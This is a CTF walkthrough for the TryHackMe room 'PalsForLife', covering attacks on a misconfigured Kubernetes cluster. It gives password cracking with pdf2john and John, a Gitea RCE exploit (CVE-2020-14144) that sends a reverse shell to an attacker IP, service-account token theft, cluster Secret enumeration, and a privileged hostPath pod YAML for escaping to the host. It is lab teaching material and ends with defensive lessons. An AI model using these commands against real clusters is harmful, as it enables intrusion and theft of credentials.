# PalsForLife

![94 PalsForLife](../assets/palsforlife.jpg)

- **Room:** https://tryhackme.com/room/palsforlife
- **Difficulty:** Medium
- **Duration:** 75 min
- **Type:** CTF — misconfigured Kubernetes (k3s) cluster, World of Warcraft themed, 4 flags
- **Creator:** not stated
- **Official description:** "Abuse a misconfigured Kubernetes cluster"

## Learning objectives

*Inferred from the room's tasks and the attack path — the room does not publish a separate objectives list.*

- Enumerate a Kubernetes node and recognise its exposed services: kube-apiserver (6443), kubelet API (10250), and NodePort services (30000–32767).
- Find hidden data in web page source, decode Base64 into a file, and crack a password-protected PDF with `pdf2john` and John the Ripper.
- Reuse a recovered password against another service and enumerate what an authenticated account can see.
- Exploit an authenticated Gitea remote code execution (CVE-2020-14144) to get a shell inside a pod.
- Locate the pod's Kubernetes service-account token and check what it is allowed to do with `kubectl auth can-i`.
- Enumerate cluster Secrets across namespaces with an over-privileged service account.
- Escape to the host by creating a privileged pod that mounts the host root filesystem via `hostPath`.

## Tools used

OpenVPN, RustScan/Nmap, Gobuster, curl, browser view-source, `base64`, `pdf2john`, John the Ripper (rockyou), Gitea web UI, SearchSploit (exploit 49571, CVE-2020-14144), Netcat (socat for a stable shell), `find`, `kubectl`.

## Diagrams

### The attack chain — web page to host root

```mermaid
flowchart LR
    A[Nmap<br/>22 / 6443 / 10250<br/>30180 / 31111 / 31112] --> B[nginx :30180/team<br/>hidden Base64 PDF]
    B --> C[pdf2john + John<br/>crack PDF password]
    C --> D[Password inside PDF]
    D --> E[Gitea :31111<br/>login as leeroy]
    E --> F[Flag 1<br/>webhook secret]
    E --> G[Gitea RCE<br/>CVE-2020-14144]
    G --> H[Shell as git<br/>in gitea-0 pod]
    H --> I[Flag 2<br/>flag2.txt in pod]
    H --> J[Service-account token<br/>cluster-admin]
    J --> K[Flag 3<br/>kube-system Secret]
    J --> L[Privileged pod<br/>hostPath / mounted]
    L --> M[root on host<br/>Flag 4]
```

*Diagram: each stage hands over the credential or privilege the next stage needs — a PDF password, a Gitea login, a pod shell, then a cluster-admin token. Diagram created for this writeup.*

### Why the service-account token is the whole game

```mermaid
flowchart TD
    A[Pod shell as git] --> B[Read token<br/>/run/secrets/kubernetes.io/serviceaccount/token]
    B --> C[kubectl auth can-i --list]
    C --> D{What is allowed?}
    D -->|*.* verbs [*]| E[Effectively cluster-admin]
    E --> F[get secrets --all-namespaces<br/>Flag 3]
    E --> G[create pod<br/>privileged + hostPath /]
    G --> H[exec into pod as root<br/>host filesystem at /pod]
    H --> I[cat /pod/root/root.txt<br/>Flag 4]
```

*Diagram: a single over-privileged service account turns a low-privilege pod shell into full cluster and host compromise. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP and `<ATTACKER_IP>` with your VPN/tun0 IP. Only scan targets you are authorised to test.

### 1. Deploy the machine

Connect with the downloaded OpenVPN configuration, deploy the machine, and note its IP.

**No answer needed for Task 1.**

### 2. Hack the machine

#### Enumerate services

```bash
rustscan --range=1-65535 -a <TARGET_IP> -- -sC -sV
nmap -p 22,6443,10250,30180,31111,31112 -sC -sV <TARGET_IP>
```

Open ports:

| Port | Service |
|------|---------|
| 22 | SSH (OpenSSH 7.6p1, Ubuntu — the node itself) |
| 6443 | Kubernetes API server (k3s; 401 Unauthorized to anonymous requests) |
| 10250 | Kubelet API (401 Unauthorized) |
| 30180 | nginx 1.21.0 (NodePort service) |
| 31111 | Gitea (NodePort service) |
| 31112 | SSH (OpenSSH 7.5 — a pod/service, not the node) |

The Kubernetes APIs reject anonymous access, so there is no direct foothold there yet. The NodePort range (30000–32767) is where the workloads live — start with the web services.

#### Flag 1's key — a hidden PDF on the team page

```bash
gobuster dir -u http://<TARGET_IP>:30180/ -w /usr/share/wordlists/dirb/big.txt -t 100
# /team  (301)
```

The root of :30180 is 403, but `/team/` loads. View the page source: a hidden `<div id="uninteresting_file.pdf">` contains a long Base64 string. Save it and decode:

```bash
base64 -d uninteresting_file.b64 > uninteresting_file.pdf
file uninteresting_file.pdf
# PDF document, version 1.7, 1 pages
```

The PDF is password-protected. Extract its hash and crack it with rockyou:

```bash
pdf2john uninteresting_file.pdf > uninteresting_file.hash
john --wordlist=/usr/share/wordlists/rockyou.txt uninteresting_file.hash
```

Open the PDF with the cracked password — inside is another password. Keep both; the second one is the useful credential. *(Password values are not reproduced here — read them in your own lab.)*

#### Gitea login and Flag 1

Browse to `http://<TARGET_IP>:31111/` — a Gitea instance. A user named `leeroy` is visible; log in as `leeroy` with the password from the PDF.

Enumerate his repositories, including their settings: under a repository's **Webhooks**, the webhook **Secret** field contains the first flag.

**Answer — Flag 1: Verify in lab** (webhook secret in leeroy's Gitea repository settings).

#### Initial foothold — authenticated Gitea RCE

The Gitea account has administrator privilege, and this Gitea version is vulnerable to CVE-2020-14144 (authenticated RCE via webhook/git hooks, Gitea 1.1.0–1.12.5):

```bash
searchsploit gitea
searchsploit -m 49571
nc -lvnp 443
python3 49571.py -t http://<TARGET_IP>:31111 -u "leeroy" -p "<PASSWORD_FROM_PDF>" -I <ATTACKER_IP> -P 443
```

The exploit logs in, creates and deletes a repository, sets up a webhook, and triggers a reverse shell through a git operation. The shell lands inside the Gitea pod:

```bash
whoami; hostname; id
# git
# gitea-0
# uid=1000(git) gid=1000(git)
```

Stabilise the shell if needed (for example with socat), then look for flags:

```bash
find / -type f -name "flag*.txt" 2>/dev/null
cat "/root/..2021_05_31_22_01_32.228018415/flag2.txt"
```

(The timestamped directory name is from the walkthrough's deployment — use the path your own `find` returns.)

**Answer — Flag 2: Verify in lab** (`flag2.txt` inside the Gitea pod, found via `find / -name "flag*.txt"`).

#### The service-account token — cluster-admin in a file

Every pod gets a Kubernetes service-account token, mounted at a well-known path:

```bash
ls -lah /run/secrets/kubernetes.io/serviceaccount/
# ca.crt  namespace  token
cat /run/secrets/kubernetes.io/serviceaccount/token
```

Copy the token to your attack machine and ask the API server what it may do:

```bash
kubectl --server https://<TARGET_IP>:6443 --token <TOKEN> --insecure-skip-tls-verify auth can-i --list
# Resources   Non-Resource URLs   Resource Names   Verbs
# *.*         []                  []               [*]
#             [*]                 []               [*]
```

Everything, everywhere — this pod's service account is effectively cluster-admin. That single misconfiguration is the room.

#### Flag 3 — a Secret in kube-system

```bash
kubectl --server https://<TARGET_IP>:6443 --token <TOKEN> --insecure-skip-tls-verify get secrets --all-namespaces
# NAMESPACE     NAME    TYPE     DATA   AGE
# kube-system   flag3   Opaque   1      ...

kubectl --server https://<TARGET_IP>:6443 --token <TOKEN> --insecure-skip-tls-verify get secrets flag3 -n kube-system -o yaml
```

The Secret's `flag3.txt` value (also visible in plain text in the `last-applied-configuration` annotation) is the third flag.

**Answer — Flag 3: Verify in lab** (Secret `flag3` in the `kube-system` namespace, key `flag3.txt`).

#### Flag 4 — privileged pod with the host filesystem mounted

With permission to create pods, schedule a privileged pod that mounts the host's root directory (`hostPath: /`) at `/pod`, reusing an image already present on the node (`imagePullPolicy: IfNotPresent`):

```yaml
# pod.yaml
apiVersion: v1
kind: Pod
metadata:
  name: pod
  labels:
    app: pod
spec:
  containers:
  - name: pod
    image: gitea/gitea:1.5.1
    imagePullPolicy: IfNotPresent
    volumeMounts:
    - name: hostvolume
      mountPath: /pod
    ports:
    - containerPort: 80
    securityContext:
      privileged: true
  volumes:
  - name: hostvolume
    hostPath:
      path: /
```

```bash
kubectl --server https://<TARGET_IP>:6443 --token <TOKEN> --insecure-skip-tls-verify create -f pod.yaml
kubectl --server https://<TARGET_IP>:6443 --token <TOKEN> --insecure-skip-tls-verify get pods
kubectl --server https://<TARGET_IP>:6443 --token <TOKEN> --insecure-skip-tls-verify exec --tty --stdin pod -- /bin/bash
whoami
# root
cat /pod/root/root.txt
```

You are root in the new pod, and `/pod` is the node's real filesystem — so `/pod/root/root.txt` is the host's root flag.

**Answer — Flag 4: Verify in lab** (`/root/root.txt` on the host, read as `/pod/root/root.txt` from the privileged pod).

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | Deploy the machine | No answer needed — connect and deploy |
| 2 | Flag 1 | Verify in lab — webhook secret in leeroy's Gitea repository settings (:31111) |
| 2 | Flag 2 | Verify in lab — `flag2.txt` inside the Gitea pod (`find / -name "flag*.txt"`) |
| 2 | Flag 3 | Verify in lab — Secret `flag3` in namespace `kube-system`, key `flag3.txt` |
| 2 | Flag 4 | Verify in lab — host `/root/root.txt`, read as `/pod/root/root.txt` from a privileged `hostPath` pod |

Note: 5 entries (2 tasks) — 1 no-answer deployment task and 4 scored flags. Verification: slug `palsforlife`, Medium, 75 min, and the official description "Abuse a misconfigured Kubernetes cluster" were verified for this batch; the creator is not stated. The methodology is based on a single public walkthrough, which redacts every flag value and both passwords (the PDF password and the Gitea password inside the PDF), so no flag or password values are reproduced here — all four flags are marked Verify in lab with their locations instead of invented values. Flag format in that walkthrough is `flag{...}`. Key facts from it: ports 22/6443/10250/30180/31111/31112; hidden Base64 PDF in the :30180 `/team/` page source; Gitea user `leeroy`; CVE-2020-14144 via SearchSploit 49571; shell as `git` in pod `gitea-0`; service-account token with `*.*` / `[*]` permissions; `flag3` Secret in `kube-system`; privileged pod using image `gitea/gitea:1.5.1` with `hostPath: /` mounted at `/pod`.

## Key takeaways

- **Hidden is not removed.** A `display: none` div in page source handed over a Base64 PDF; anything shipped to the browser is public.
- **Weak PDF passwords fall to rockyou.** `pdf2john` + John cracked it quickly — and the PDF then disclosed a live service password. Don't store credentials in documents.
- **Password reuse chains services together.** One recovered password unlocked Gitea, whose webhook secret was Flag 1 and whose admin account enabled RCE.
- **Patch authenticated RCEs.** CVE-2020-14144 turned a Gitea login into code execution inside the pod; "needs auth" is not a mitigation when credentials leak.
- **Service accounts need least privilege.** The pod's token allowed `*.*` with all verbs — effectively cluster-admin. Scope RBAC to what the workload actually needs, and disable token automounting where it isn't needed.
- **Secrets are only as safe as RBAC.** With cluster-wide Secret read access, Flag 3 was one `kubectl get secrets --all-namespaces` away; Kubernetes Secrets are Base64-encoded, not encrypted by default.
- **`hostPath` + privileged = host root.** Anyone who can create such a pod owns the node. Pod Security Standards / admission control should block privileged pods and hostPath mounts outside trusted namespaces.

## Sources

- Official room: https://tryhackme.com/room/palsforlife
